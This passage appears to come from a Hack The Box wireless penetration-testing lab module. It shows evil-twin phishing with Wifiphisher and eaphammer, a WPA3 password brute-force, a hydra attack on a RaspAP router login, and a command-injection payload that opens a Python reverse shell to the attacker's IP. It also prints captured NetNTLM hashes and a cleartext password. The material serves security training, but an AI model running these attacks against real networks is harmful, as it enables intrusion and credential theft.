Recovered........: 0/1 (0.00%) Digests
Progress.........: 260000/260000 (100.00%)
Rejected.........: 0/260000 (0.00%)
Restore.Point....: 5/5 (100.00%)
Restore.Sub.#1...: Salt:0 Amplifier:51999-52000 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: Asodasdsadasd5 -> Saodsadsad5
Hardware.Mon.#1..: Util: 30%

Started: Tue Oct 21 10:01:38 2025
Stopped: Tue Oct 21 10:11:45 2025
```

We can switch to the Evil-Twin (rogue AP) approach. Common Evil-Twin/MiTM options include the following:

- Phishing/captive portal attacks (e.g., Wifiphisher, Nagaw, Wifipumpkin3, Fluxion, Airgeddeon, etc.)
- Remote code execution delivery (msfvenom payloads combined with phishing tools such as Wifiphisher)
- Classic MiTM techniques after client connection (ARP spoofing, DNS spoofing, etc.)


Let's use `wifiphisher`’s `firmware-upgrade` (phishing) template to create a rogue AP and observe whether client connects to it.

If we run netstat to check active ports, we’ll see that port 53 is currently being used by `systemd-resolved`. We should stop that service before launching wifiphisher, since wifiphisher needs to run dnsmasq on port 53 when hosting the rogue AP.

```shell
netstat -tulpan
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name    
tcp        0      0 127.0.0.53:53           0.0.0.0:*               LISTEN      233/systemd-resolve 
tcp6       0      0 :::6566                 :::*                    LISTEN      1/init              
tcp6       0      0 ::1:3350                :::*                    LISTEN      249/xrdp-sesman     
tcp6       0      0 :::22                   :::*                    LISTEN      1/init              
tcp6       0      0 :::3389                 :::*                    LISTEN      263/xrdp            
tcp6       0      0 10.0.3.4:3389           10.0.3.1:56850          ESTABLISHED 345/xrdp            
udp        0      0 127.0.0.53:53           0.0.0.0:*                           233/systemd-resolve 
udp        0      0 10.0.3.47:68            0.0.0.0:*                           226/systemd-network 
udp        0      0 0.0.0.0:5353            0.0.0.0:*                           185/avahi-daemon: r 
udp        0      0 0.0.0.0:40759           0.0.0.0:*                           185/avahi-daemon: r 
udp6       0      0 :::56211                :::*                                185/avahi-daemon: r 
udp6       0      0 :::5353                 :::*                                185/avahi-daemon: r
```

Facilitating the termination of the service can be done using the `systemctl` command:

```shell
systemctl stop systemd-resolved
```

To host the fake Access Point (AP) with a custom firmware page, we can execute the following `wifiphisher` command:

```shell
wifiphisher -aI wlan1 -eI wlan2 -p firmware-upgrade --handshake-capture HTB-01.cap -kN
[*] Starting Wifiphisher 1.4GIT ( https://wifiphisher.org ) at 2025-10-21 10:12
[+] Timezone detected. Setting channel range to 1-13
[+] Selecting wlan2 interface for the deauthentication attack
[+] Selecting wlan1 interface for creating the rogue Access Point
[+] Changing wlan1 MAC addr (BSSID) to 00:00:00:aa:8b:86
[+] Changing wlan1 MAC addr (BSSID) to 00:00:00:44:76:16
[*] Cleared leases, started DHCP, set up iptables
```

Explanation of the command options:

| Argument | Description |
| ----------- | ----------- |
| `-aI wlan1` | Specifies the interface (wlan1) that will host the rogue AP. |
| `-eI wlan2` | Specifies the interface (wlan2) that will perform the deauthentication and DOS attack. |
| `-p firmware-upgrade` | Selects the phishing scenario, in this case, a fake firmware update page. |
| `--handshake-capture HTB-01.cap` | Provides the path to the valid captured handshake file (HTB-01.cap), which will be used to check the correct WPA key when the victim connects to the rogue AP. |
| `-kN` | Prevents the attack from stopping the NetworkManager, allowing us to maintain other network functionalities on the attacking machine.|

Once the target network is identified, we press `[Enter]` to select it. Wifiphisher then automatically performs a deauthentication attack, disconnecting clients currently connected to the target network. Afterward, the disconnected clients are redirected to the rogue access point, which is now broadcasting, prompting them attempt to reconnect.

![Network scan list showing two Wi-Fi networks: StarLight-SEC (WPA2) and StarLight-BYOD (WPA2), each with 0% power, 1 client, vendor unknown.](images/module-305-035.png)
![Wifiphisher running, waiting for WPA key from clients of fake AP “StarLight-BYOD” on channel 1, interface wlan1; no connected victims or HTTP requests yet.](images/module-305-034.png)


The rogue AP appears to clients as the legitimate network, leading them to interact with the phishing page (such as the fake firmware upgrade page).

![Firmware upgrade page with terms and conditions, WPA2 key field, and “Start Upgrade” button.](images/module-305-033.png)

After the victim enters valid credentials, Wifiphisher captures them and displays the details in the terminal log. The captive portal then shows a fake firmware upgrade progress page, deceiving the victim into believing that the router is undergoing an upgrade. This creates a convincing illusion of a legitimate process, further increasing the likelihood of the victim falling for the attack.

![Wifiphisher captures a POST request from 10.0.0.46 with a password submitted to a fake login page on StarLight-BYOD.](images/module-305-032.png)
![Firmware upgrade in progress screen with progress bar and message: do not disconnect or turn off the router.](images/module-305-031.png)

Before proceeding with the next attack, it's good practice to reset the network interfaces to their normal state and restart the `systemd-resolved` by running the following commands:

```shell
systemctl restart NetworkManager
systemctl restart systemd-resolved
```

This ensures that the Wi-Fi interfaces are properly restored and ready for further use, especially if any network management changes were made during the previous attack.


# Compromising WPA3 Wi-Fi Network

---

In this section, we will focus on attacking our second target, `StarLight-SEC`. During reconnaissance, we observed that the APs appear to be deployed in infrastructure (not ad-hoc) mode, use WPA3 authentication, and are not running in transition mode.

Since the AP is not running in transition mode, it leaves us with two viable attack paths:

- Online brute‑forcing
- Collider Evil‑Twin attack

We start by performing online bruteforcing against the target AP. 

![Attacker sends “Is this the correct password?” to WPA3-SAE AP; AP replies “No, here’s a deauthentication.”](images/module-305-036.png)


We will use `Wacker` to perform a brute-force attack, which is installed in the `/opt/wacker` directory. To begin the attack, we must navigate to the tool's location by running the following command:

```shell
cd /opt/wacker
```

`Wacker` requires us to specify the frequency at which our target AP is operating. For the 2.4 GHz band, there are 14 channels of operation, each with its respective frequency. During reconnaissance, we identified that our target AP is running on channel 1, with a frequency of `2412 MHz`. Therefore, we can initiate the brute-force attack by executing the following command:

```shell
sudo python3 wacker.py --interface wlan0 --wordlist wordlist.txt.aaa --ssid StarLight-SEC --freq 2412 --bssid D8:D4:3D:E1:29:D5
```

To accelerate the online brute-force attack, Wacker can utilize multiple interfaces to attempt password guesses simultaneously. For example, with four interfaces running in parallel, we can perform four password attempts at a time and increase the attack rate significantly.

![Attacker tests multiple passwords on WPA3-SAE AP using several wireless interfaces; receives "password5 is correct" response when the right password is found.](images/module-305-037.png)

We can use the `iwconfig` command to check how many wireless interfaces are available on the system:

```shell
iwconfig

wlan0     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on

wlan2     IEEE 802.11  Mode:Monitor  Frequency:2.412 GHz  Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:on

wlan1     IEEE 802.11  Mode:Master  Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Power Management:on

wlan3     IEEE 802.11  ESSID:off/any  
          Mode:Managed  Access Point: Not-Associated   Tx-Power=20 dBm   
          Retry short limit:7   RTS thr:off   Fragment thr:off
          Encryption key:off
          Power Management:on
```

From the output above, we can see that there are four available interfaces. Wacker also provides a script for splitting a wordlist into incremental chunks, allowing each interface to work on a unique portion of the list. This prevents multiple interfaces from attempting the same passwords, thereby reducing redundant guesses and further boosting efficiency. For example, the following command, run from the `/opt/wacker` directory, specifies the wordlist as `/opt/rockyou.txt` and splits it into four chunks. The number of chunks can be adjusted to match the number of available wireless interfaces.

```shell
bash split.sh 4 /opt/rockyou.txt
  3586098 rockyou.txt.aaa
  3586098 rockyou.txt.aab
  3586098 rockyou.txt.aac
  3586098 rockyou.txt.aad
 14344392 total
```

Once the wordlist has been split, we can launch the attack on each interface individually. We can create a simple Bash script with following content, named `simplify.sh`, using a preferred text editor:

```bash
#!/bin/sh

xterm -e bash -c "python3 wacker.py --interface wlan0 --wordlist rockyou.txt.aaa --ssid StarLight-SEC --freq 2412 --bssid D8:D4:3D:E1:29:D5; read -p 'Attempt Finished'"&
xterm -e bash -c "python3 wacker.py --interface wlan1 --wordlist rockyou.txt.aab --ssid StarLight-SEC --freq 2412 --bssid D8:D4:3D:E1:29:D5; read -p 'Attempt Finished'"&
xterm -e bash -c "python3 wacker.py --interface wlan2 --wordlist rockyou.txt.aac --ssid StarLight-SEC --freq 2412 --bssid D8:D4:3D:E1:29:D5; read -p 'Attempt Finished'"&
xterm -e bash -c "python3 wacker.py --interface wlan3 --wordlist rockyou.txt.aad --ssid StarLight-SEC --freq 2412 --bssid D8:D4:3D:E1:29:D5; read -p 'Attempt Finished'"&
```

Each command in the script opens a new `xterm` terminal and executes `wacker` against the target using the specified wordlists simultaneously, eliminating the need to run each command manually. To launch the multi-interface brute-force attack using this method, simply execute the Bash script we created.

```shell
sudo bash simplify.sh
```

![Four terminal windows running password-cracking tools, each showing progress, speed in words/sec, elapsed time, and estimated hours to exhaust the wordlist.](images/module-305-039.png)


While the brute‑force attempt runs, let’s consider fallback strategies. If brute-forcing fails, we can switch to a collider Evil‑Twin/MiTM approach to capture credentials or evaluate captive portal behavior. For a collider Evil‑Twin, we deploy a rogue AP configured for WPA2‑PSK with the same BSSID and ESSID as the target AP to induce MAC‑collision events; clients will then observe an AP advertising both WPA2 and WPA3, which can create a Denial‑of‑Service condition. We pair this with a second rogue AP (open) to entice users to connect. Common Evil‑Twin/MiTM techniques to consider include:

- Phishing/captive‑portal simulations (e.g., Wifiphisher, Nagaw, Wifipumpkin3)
- Remote code execution delivery (msfvenom payloads combined with phishing tools such as wifiphisher)
- Classic MiTM techniques after client connection (ARP spoofing, DNS spoofing, etc.)

However, after some time, the correct password appears in one of the brute‑force terminals (xterm) and we can successfully connect to the AP with it.

![Four terminal windows running password-cracking; top left shows "Found the password" and "Attempt Finished," others continue processing.](images/module-305-038.png)

---

## Moving On

Now that we have obtained the WPA3 network password, in the next section, we will focus on enumerating the gateway. We will identify the router type and review it for any known vulnerabilities, documenting our findings for further analysis.


# Router Exploitation

---

In the previous section, we obtained credentials for the WPA3 network `StarLight-SEC` and successfully connected. 

![Notification: Connected to Wi-Fi network “StarLight-SEC.”](images/module-305-040.png)


Running `ifconfig` confirms that the interface has received an IP address from the network.

```shell
ifconfig wlan0
wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.3.141.77  netmask 255.255.255.0  broadcast 10.3.141.255
        inet6 fe80::61d7:3249:dfb8:4a1e  prefixlen 64  scopeid 0x20<link>
        ether 02:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 15  bytes 2562 (2.5 KB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 74  bytes 13500 (13.5 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

To identify the network gateway, we can use the `route -n` command, as shown below:

```shell
route -n
Kernel IP routing table
Destination     Gateway         Genmask         Flags Metric Ref    Use Iface
0.0.0.0         10.0.3.1        0.0.0.0         UG    100    0        0 eth0
0.0.0.0         10.3.141.1      0.0.0.0         UG    600    0        0 wlan0
10.0.3.0        0.0.0.0         255.255.255.0   U     0      0        0 eth0
10.3.141.0      0.0.0.0         255.255.255.0   U     600    0        0 wlan0
```

From the output above, it is clear that the gateway is at the IP address `10.3.141.1`. We proceed to start Google Chrome using the following command:

```shell
google-chrome --no-sandbox --user-data-dir
```

Navigating to this IP address in the browser displays the following login page.

![Browser login popup for 10.3.141.1, warning “connection to this site is not private,” with username and password fields.](images/module-305-041.png)


We can perform an Nmap scan against the gateway to identify the web application’s technology stack.

```shell
nmap 10.3.141.1 -p80 -sC -sV

80/tcp open  http    lighttpd 1.4.63
| http-auth: 
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=RaspAP
| http-cookie-flags: 
|   /: 
|     PHPSESSID: 
|_      httponly flag not set
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: lighttpd/1.4.63
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
MAC Address: D8:D4:3D:E1:29:D5 (Unknown)
```

The output indicates the gateway is running a `RaspAP` login page. We can attempt several credential pairs (e.g., admin:admin and admin:secret), but none work. Inspecting the login page’s Authorization header in `Developer Tools (F12)` reveals that it uses `HTTP Basic Auth`. 

![Browser login popup for 10.3.141.1 with dev tools showing 401 Unauthorized and HTTP Basic Authorization header.](images/module-305-042.png)

We can attempt a brute‑force attack with a tool like `hydra`. Hydra expects a `user:pass` combination file when using the `-C` option. Since our current wordlist contains only passwords, we need to prepend the default username (admin) to each password to create a `user:pass` combination file. We can use `sed` to prepend username to each password, as shown in the following command.

```shell
sed -i -e 's/^/admin:/' /opt/wordlist.txt
```

For HTTP Basic Auth brute-force, we can use the `http-get` (or `http-head`) module in Hydra as follows. 

```shell
hydra -C /opt/wordlist.txt 10.3.141.1 -s 80 http-get /
Hydra v9.2 (c) 2021 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2025-10-22 21:49:46
[DATA] max 16 tasks per 1 server, overall 16 tasks, 10000 login tries, ~625 tries per task
[DATA] attacking http-get://10.3.141.1:80/
[80][http-get] host: 10.3.141.1   login: admin   password: <SNIP>
1 of 1 target successfully completed, 1 valid password found
[WARNING] Writing restore file because 1 final worker threads did not complete until end.
[ERROR] 1 target did not resolve or could not be connected
[ERROR] 0 target did not complete
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2025-10-22 21:50:38
```

Explanation of the command:

- `-C /opt/wordlist.txt` — A file containing `user:pass` on each line.
- `10.3.141.1` — The target host.
- `http-get /` — The Hydra module and path; `http-get` works for HTTP Basic Auth (we can use `http-head` as an alternative).
- `-s 80` — The port.

Hydra successfully brute‑forced the credentials, and we can log in to RaspAP using the obtained credentials.

![RaspAP dashboard with “Hotspot active” status, wlan0 up, hourly traffic graph showing zero activity, and sidebar menu including “About RaspAP.”](images/module-305-044.png)


Navigating to the `About` page shows the RaspAP version `2.6.6`, which is known to have a [Command Injection vulnerability](https://github.com/advisories/GHSA-7vph-p634-vrqf). Looking for an exploit, we come across the following Python3 [script](https://www.exploit-db.com/exploits/50224).

![RaspAP “About” page showing version 2.6.6, green cube logo, and project credits.](images/module-305-043.png)


The exploit requires the RaspAP IP, RaspAP port, our local IP, and local port for the reverse shell. We can find our IP using the `ifconfig` command.

```shell
ifconfig wlan0
wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.3.141.77  netmask 255.255.255.0  broadcast 10.3.141.255
        inet6 fe80::b427:eae8:625f:9153  prefixlen 64  scopeid 0x20<link>
        ether 42:00:00:00:01:00  txqueuelen 1000  (Ethernet)
        RX packets 4261  bytes 1562488 (1.5 MB)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 4623  bytes 498623 (498.6 KB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

We start a netcat listener on local port `1337` in our case.

```shell
nc -nvlp 1337
Listening on 0.0.0.0 1337
```

By executing the exploit with the required parameters, we presumably will establish a reverse shell connection to our Netcat listener on port 1337.

```shell
python3 50224 10.3.141.1 80 admin <REDACTED> 10.3.141.77 1337
Exploit send.
Done
```

After several minutes, there is still no reverse shell connection being established, indicating the exploit is not succeeding. We can attempt a manual exploitation. To do so, we will visit the `/wpa_conf` endpoint and capture the request in Burp Suite. We then append the following payload at the end of the request (the payload uses IP 10.3.141.77 and port 1337).

```payload
&&connect=wlan;%20python3+-c+'import+os,pty,socket%3bs%3dsocket.socket()%3bs.connect(("10.3.141.77",1337))%3b[os.dup2(s.fileno(),f)for+f+in(0,1,2)]%3bpty.spawn("/bin/bash")'
```

![Burp Suite intercept showing HTTP POST to /wpa_conf with a long URL-encoded payload containing a reverse shell command.](images/module-305-045.png)

We click the `Send` button in Burp Suite to send the request and receive the reverse shell.

```shell
nc -nvlp 1337
Listening on 0.0.0.0 1337
Connection received on 10.3.141.1 33606
www-data@RaspAP:/var/www/html$ whoami
whoami
www-data
```

---

## Next Steps

With this, we conclude the testing for `Clinic-2`. Next, we will turn our attention to the final target, `Corporate HQ`, where we will identify misconfigurations in the Wi-Fi network and determine whether it can be compromised to pivot into internal network.


# Compromising an Enterprise Wi-Fi Network

---

Now let’s move on to our final target, `StarLight-ENT`. The term "`ENT`" suggests that this might be an enterprise network, but it’s always best to confirm by manually enumerating the access point’s authentication type. We can use `airodump-ng` for this purpose.

First, let’s change the mode of our `wlan0` interface into monitor mode using `airmon-ng`.

```shell
sudo airmon-ng start wlan0

Found 4 processes that could cause trouble.
Kill them using 'airmon-ng check kill' before putting
the card in monitor mode, they will interfere by changing channels
and sometimes putting the interface back in managed mode

    PID Name
    183 avahi-daemon
    197 wpa_supplicant
    200 avahi-daemon
    211 NetworkManager

PHY	Interface	Driver		Chipset

phy1	wlan0		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
		(mac80211 monitor mode vif enabled for [phy1]wlan0 on [phy1]wlan0mon)
		(mac80211 station mode vif disabled for [phy1]wlan0)
phy2	wlan1		mac80211_hwsim	HTB Chipset of 802.11 radio(s) for mac80211
```

With the adapter in monitor mode, we can now use `airodump-ng` to conduct initial reconnaissance with the renamed adapter `wlan0mon`. After letting it run for a bit, we see one available SSID named `StarLight-ENT`.


```shell
sudo airodump-ng wlan0mon


 CH 10 ][ Elapsed: 36 s ][ 2025-08-20 10:02 

 BSSID              PWR  Beacons    #Data, #/s  CH   MB   ENC CIPHER  AUTH ESSID

 9C:9A:03:39:BD:7A  -47       14        0    0   1   54   WPA2 CCMP   MGT  StarLight-ENT       

 BSSID              STATION            PWR   Rate    Lost    Frames  Notes  Probes
```

Looking at the output, we can see `MGT` under the Authentication column. This means that we are dealing with a WPA2-Enterprise network. To attack it, we can try an Evil-Twin attack to attempt credential theft by setting up a malicious access point. We can achieve this with [eaphammer](https://github.com/s0lst1c3/eaphammer).

First, we need to generate a certificate for our malicious access point. To do so, follow the on-screen prompts using the `--cert-wizard` option, supplying the required data for each step (this may differ from the example).

```shell
sudo /opt/eaphammer/eaphammer --cert-wizard



 .__                                         
 ____ _____  ______ |  |__ _____    _____   _____   ___________ 
_/ __ \\__  \ \____ \|  |  \\__  \  /     \ /     \_/ __ \_  __ \
\  ___/ / __ \|  |_> >   Y  \/ __ \|  Y Y  \  Y Y  \  ___/|  | \/
 \___  >____  /   __/|___|  (____  /__|_|  /__|_|  /\___  >__|   
 \/     \/|__|        \/     \/      \/      \/     \/       


 Now with more fast travel than a next-gen Bethesda game. >:D

 Version:  1.14.0
 Codename:  Final Frontier
 Author:  @s0lst1c3
 Contact:  gabriel<<at>>transmitengage.com

    
[?] Am I root?
[*] Checking for rootness...
[*] I AM ROOOOOOOOOOOOT
[*] Root privs confirmed! 8D
[*] Please enter two letter country code for certs (i.e. US, FR)
: US
[*] Please enter state or province for certs (i.e. Ontario, New Jersey)
: FL
[*] Please enter locale for certs (i.e. London, Hong Kong)
: Tampa
[*] Please enter organization for certs (i.e. Evil Corp)
: HTB
[*] Please enter org unit for certs (i.e. Hooman Resource Says)
: IT
[*] Please enter email for certs (i.e. cyberz@h4x0r.lulz)
: it@htb.int
[*] Please enter common name (CN) for certs.
: HTB IT
[CW] Creating CA cert and key pair...
[CW] Complete!
[CW] Writing CA cert and key pair to disk...
[CW] New CA cert and private key written to: /opt/eaphammer/certs/ca/HTB IT.pem
[CW] Complete!
[CW] Creating server private key...
[CW] Complete!
[CW] Using server private key to create CSR...
[CW] Complete!
[CW] Creating server cert using CSR and signing it with CA key...
[CW] Complete!
[CW] Writing server cert and key pair to disk...
[CW] Complete!
[CW] Activating full certificate chain...
[CW] Complete!
```

Next, we will use `eaphammer` to deploy a malicious access point. As an initial test, we will attempt a downgrade (using `--negotiate weakest`) to determine whether clients fall back to weaker authentication methods, for example, those that could expose credentials in clear text (such as GTC). This test helps identify whether clients are vulnerable to downgrade-based credential capture.

```shell
sudo /opt/eaphammer/eaphammer --interface wlan1 --negotiate weakest --auth wpa-eap --essid StarLight-ENT --creds


 .__                                         
 ____ _____  ______ |  |__ _____    _____   _____   ___________ 
_/ __ \\__  \ \____ \|  |  \\__  \  /     \ /     \_/ __ \_  __ \
\  ___/ / __ \|  |_> >   Y  \/ __ \|  Y Y  \  Y Y  \  ___/|  | \/
 \___  >____  /   __/|___|  (____  /__|_|  /__|_|  /\___  >__|   
 \/     \/|__|        \/     \/      \/      \/     \/       


 Now with more fast travel than a next-gen Bethesda game. >:D

 Version:  1.14.0
 Codename:  Final Frontier
 Author:  @s0lst1c3
 Contact:  gabriel<<at>>transmitengage.com

    
[?] Am I root?
[*] Checking for rootness...
[*] I AM ROOOOOOOOOOOOT
[*] Root privs confirmed! 8D
[*] Saving current iptables configuration...
sh: 1: iptables-save: not found
[*] Reticulating radio frequency splines...

[*] Using nmcli to tell NetworkManager not to manage wlan1...

100%|█████████████████████████████████████████████████████████████| 1/1 [00:01<00:00,  1.00s/it]

[*] Success: wlan1 no longer controlled by NetworkManager.
[*] WPA handshakes will be saved to /opt/eaphammer/loot/wpa_handshake_capture-2025-08-20-10-07-01-M6iZPVPDpWY4PIB40L9LRk9wVnQJl253.hccapx

[hostapd] AP starting...

Configuration file: /opt/eaphammer/tmp/hostapd-2025-09-20-10-07-01-rKsSR2Q6rti2nC7BppAgzMTLUlPwWkYB.conf
wlan1: interface state UNINITIALIZED->COUNTRY_UPDATE
Using interface wlan1 with hwaddr 00:11:22:33:44:00 and ssid "StarLight-ENT"
wlan1: interface state COUNTRY_UPDATE->ENABLED
wlan1: AP-ENABLED 


Press enter to quit...
```

For the attack to work, we must be on the same channel as the target network. In our case, this is channel `1`, so we can set it explicitly using `iwconfig` on the `wlan0mon` interface.

```shell
sudo iwconfig wlan0mon channel 1
```

Next, we need to deauthenticate clients so they automatically reconnect to our malicious access point using `aireplay-ng` by specifying the BSSID of the AP.

```shell
sudo aireplay-ng --deauth 5 -a 9C:9A:03:39:BD:7A  wlan0mon 

10:16:14  Waiting for beacon frame (BSSID: 9C:9A:03:39:BD:7A) on channel 1
NB: this attack is more effective when targeting
a connected wireless client (-c <client's mac>).
10:16:14  Sending DeAuth (code 7) to broadcast -- BSSID: [9C:9A:03:39:BD:7A]
10:16:14  Sending DeAuth (code 7) to broadcast -- BSSID: [9C:9A:03:39:BD:7A]
10:16:15  Sending DeAuth (code 7) to broadcast -- BSSID: [9C:9A:03:39:BD:7A]
10:16:15  Sending DeAuth (code 7) to broadcast -- BSSID: [9C:9A:03:39:BD:7A]
10:16:16  Sending DeAuth (code 7) to broadcast -- BSSID: [9C:9A:03:39:BD:7A]
```

Checking back in the other terminal where `eaphammer` is running, we successfully deauthenticated the client and obtained a `NetNTLM` hash and a `cleartext` password when the client reauthenticated.

```shell
<SNIP>

wlan1: STA 00:1b:44:a7:48:62 IEEE 802.11: authenticated
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.11: associated (aid 1)
wlan1: CTRL-EVENT-EAP-STARTED 00:1b:44:a7:48:62
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=25


mschapv2: Sat Sep 20 10:16:28 2025
 domain\username:       jdorian
 username:          jdorian
 challenge:         aa:f2:44:ed:0b:4e:d3:b3
 response:          a9:36:21:d5:c0:63:94:68:0a:fa:ad:8d:d8:96:26:00:55:51:55:ea:a0:51:de:c2

 jtr NETNTLM:           jdorian:$NETNTLM$aaf244ed0b4ed3b3$a93621d5c06394680afaad8dd8962600555155eaa051dec2

 hashcat NETNTLM:       jdorian::::a93621d5c06394680afaad8dd8962600555155eaa051dec2:aaf244ed0b4ed3b3


OpenSSL: EVP_DigestInit_ex failed: error:0308010C:digital envelope routines::unsupported
wlan1: CTRL-EVENT-EAP-FAILURE 00:1b:44:a7:48:62
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.1X: authentication failed - EAP type: 0 (unknown)
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.1X: Supplicant used different EAP type: 25 (PEAP)
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.11: deauthenticated due to local deauth request
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.11: authenticated
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.11: associated (aid 1)
wlan1: CTRL-EVENT-EAP-STARTED 00:1b:44:a7:48:62
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=1
wlan1: CTRL-EVENT-EAP-PROPOSED-METHOD vendor=0 method=25


GTC: Sat Sep 20 10:16:51 2025
 username:  jdorian
 password:  <SNIP>
wlan1: CTRL-EVENT-EAP-FAILURE 00:1b:44:a7:48:62
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.1X: authentication failed - EAP type: 0 (unknown)
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.1X: Supplicant used different EAP type: 25 (PEAP)
wlan1: STA 00:1b:44:a7:48:62 IEEE 802.11: deauthenticated due to local deauth request
```

Using this credential pair, we'll authenticate to the `StarLight-ENT` AP to test the credentials and see if this gains us any additional access. This can be done via the GUI or the command line. To do this via the GUI, click the network icon in the top right and select the `StarLight-ENT` network. When the wireless authentication pop-up appears, select `Protected EAP (PEAP)` under `Authentication` and check the box for `No CA certificate is required`. Next, enter the credentials we obtained for the `jdorian` user and click `Connect`.

![Wi-Fi authentication dialog for network “StarLight-ENT” using WPA2-Enterprise PEAP; username field shows "jdorian" and password is entered.](images/module-305-046.png)


It may take some time to connect, but once connected, we'll check whether this wireless network grants us access to any additional subnets.

```shell
sudo netstat -rn

Kernel IP routing table
Destination     Gateway         Genmask         Flags   MSS Window  irtt Iface
0.0.0.0         172.16.10.60    0.0.0.0         UG        0 0          0 wlan2
10.0.0.0        0.0.0.0         255.255.255.0   U         0 0          0 eth0
10.0.3.0        0.0.0.0         255.255.255.0   U         0 0          0 htbnet0
172.16.10.0     0.0.0.0         255.255.255.0   U         0 0          0 wlan2
```

As seen in the output above, we now have access to the `172.16.10.0/24` subnet via the `wlan2` interface. Due to the naming convention, this is likely the internal corporate network, where we will likely encounter an Active Directory environment. 


---

## Moving On

In the next section, we will begin enumerating this new network to identify possible attack paths to gain a foothold, move laterally, and achieve domain compromise.


<div class="alert alert-primary fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i> Note: Please wait 5-7 minutes after the target spawns before connecting.
</div>
<br>


# AD Enumeration & Internal Foothold

---

In the previous section, we successfully performed an Evil-Twin attack against the `StarLight-ENT` enterprise wireless network and obtained the following cleartext credential pair: `jdorian`:`P4ssw0rd123456789`. Let's now see if we can reach any additional assets. If everything goes according to plan, we will have internal network access and be able to interact with the Active Directory environment using the `jdorian` user credentials.

Once connected, we confirm that our `wlan0` interface has been assigned an IP address in the `172.16.10.0/24` subnet using the `ifconfig` command.

```shell
ifconfig wlan0

wlan0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
 inet 172.16.10.33  netmask 255.255.255.0  broadcast 172.16.10.255
 inet6 fe80::b7dd:5e8f:5553:f5d1  prefixlen 64  scopeid 0x20<link>
 ether 02:00:00:00:02:00  txqueuelen 1000  (Ethernet)
 RX packets 19  bytes 3160 (3.1 KB)
 RX errors 0  dropped 0  overruns 0  frame 0
 TX packets 42  bytes 6054 (6.0 KB)
 TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

As mentioned in the previous section, our routing table also includes a new route to the `172.16.10.0/24` subnet. 

```shell
sudo netstat -rn

Kernel IP routing table
Destination     Gateway         Genmask         Flags   MSS Window  irtt Iface
0.0.0.0         172.16.10.60    0.0.0.0         UG        0 0          0 wlan0
10.0.0.0        0.0.0.0         255.255.255.0   U         0 0          0 eth0
10.0.3.0        0.0.0.0         255.255.255.0   U         0 0          0 htbnet0
172.16.10.0     0.0.0.0         255.255.255.0   U         0 0          0 wlan0
```

Let's perform a quick ping sweep using Nmap to identify live hosts in the environment. This gives us six total - five if we exclude `.33`, our wlan0 IP.

```shell
sudo nmap -v -n -sn  172.16.10.0/24  | awk '/is up/ {print up}; {gsub (/\(|\)/,""); up = $NF}'

172.16.10.5
172.16.10.60
172.16.10.71
172.16.10.72
172.16.10.93
172.16.10.33
```

We may need to run the above command a few times to ensure we capture all the IP addresses. Occasionally, 1–2 IPs may be missed during the scan, so running it repeatedly is recommended.

Next, we'll perform an Nmap scan of the top TCP ports on the five hosts to see what we can access in the environment. 

```shell
sudo nmap --open -iL scope

Starting Nmap 7.80 ( https://nmap.org ) at 2025-08-22 04:42 PDT
Nmap scan report for 172.16.10.5
Host is up (0.000077s latency).
Not shown: 997 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
53/tcp open  domain
80/tcp open  http
MAC Address: 9C:9A:03:39:BD:7A (Unknown)

Nmap scan report for 172.16.10.60
Host is up (0.000089s latency).
Not shown: 997 closed ports
PORT   STATE SERVICE
22/tcp open  ssh
53/tcp open  domain
80/tcp open  http
MAC Address: 9C:9A:03:39:BD:7A (Unknown)

Nmap scan report for 172.16.10.71
Host is up (0.014s latency).
Not shown: 999 filtered ports
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT   STATE SERVICE
80/tcp open  http
MAC Address: 9C:9A:03:39:BD:7A (Unknown)

Nmap scan report for 172.16.10.72
Host is up (0.012s latency).
Not shown: 989 filtered ports
Some closed ports may be reported as filtered due to --defeat-rst-ratelimit
PORT     STATE SERVICE
53/tcp   open  domain
88/tcp   open  kerberos-sec
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
389/tcp  open  ldap
445/tcp  open  microsoft-ds
464/tcp  open  kpasswd5
593/tcp  open  http-rpc-epmap
636/tcp  open  ldapssl
3268/tcp open  globalcatLDAP
3269/tcp open  globalcatLDAPssl
MAC Address: 9C:9A:03:39:BD:7A (Unknown)

Nmap scan report for 172.16.10.33
